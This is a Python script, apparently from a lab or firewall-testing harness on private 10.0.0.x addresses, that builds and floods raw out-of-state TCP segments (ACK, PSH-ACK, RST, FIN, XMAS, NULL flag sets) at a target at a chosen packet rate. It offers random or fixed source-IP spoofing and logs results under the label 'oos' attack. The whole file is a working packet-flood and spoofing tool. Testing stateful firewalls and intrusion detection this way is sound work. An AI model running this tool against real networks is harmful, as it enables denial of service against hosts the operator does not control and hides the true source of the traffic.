#!/usr/bin/env python3
"""Out-of-state TCP segments (no handshake): ACK, PSH-ACK, RST, FIN, XMAS, NULL.

--flags uses letters F S R P A U, e.g. A, PA (default), R, FPU, "" (NULL).
"""
import argparse
import json
import random

import raw

HOSTS = ("10.0.0.1", "10.0.0.2", "10.0.0.66", "10.0.0.100")


def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--target", default="10.0.0.100")
    p.add_argument("--dport", type=int, default=80)
    p.add_argument("--flags", default="PA")
    p.add_argument("--spoof", default="none", help="none | random | fixed IP")
    p.add_argument("--src", default="10.0.0.66")
    p.add_argument("--payload", default="GET / HTTP/1.1\r\nHost: srv\r\n\r\n")
    p.add_argument("--pps", type=int, default=200)
    p.add_argument("--duration", type=float, default=10)
    p.add_argument("--count", type=int, default=0)
    p.add_argument("--json")
    a = p.parse_args()

    flags = raw.parse_flags(a.flags)
    payload = a.payload.encode() if flags & raw.PSH else b""

    def make(i):
        src = a.src if a.spoof == "none" else (raw.random_ip(exclude=HOSTS) if a.spoof == "random" else a.spoof)
        ack = random.randint(0, 0xFFFFFFFF) if flags & raw.ACK else 0
        return raw.tcp_packet(src, a.target, random.randint(1024, 65535), a.dport, flags,
                              ack=ack, payload=payload)

    res = raw.send_loop(make, a.target, a.pps, a.duration, a.count)
    res.update(attack="oos", flags=raw.flags_str(flags), target=a.target, spoof=a.spoof, pps=a.pps)
    if a.json:
        with open(a.json, "w") as f:
            json.dump(res, f)


if __name__ == "__main__":
    main()
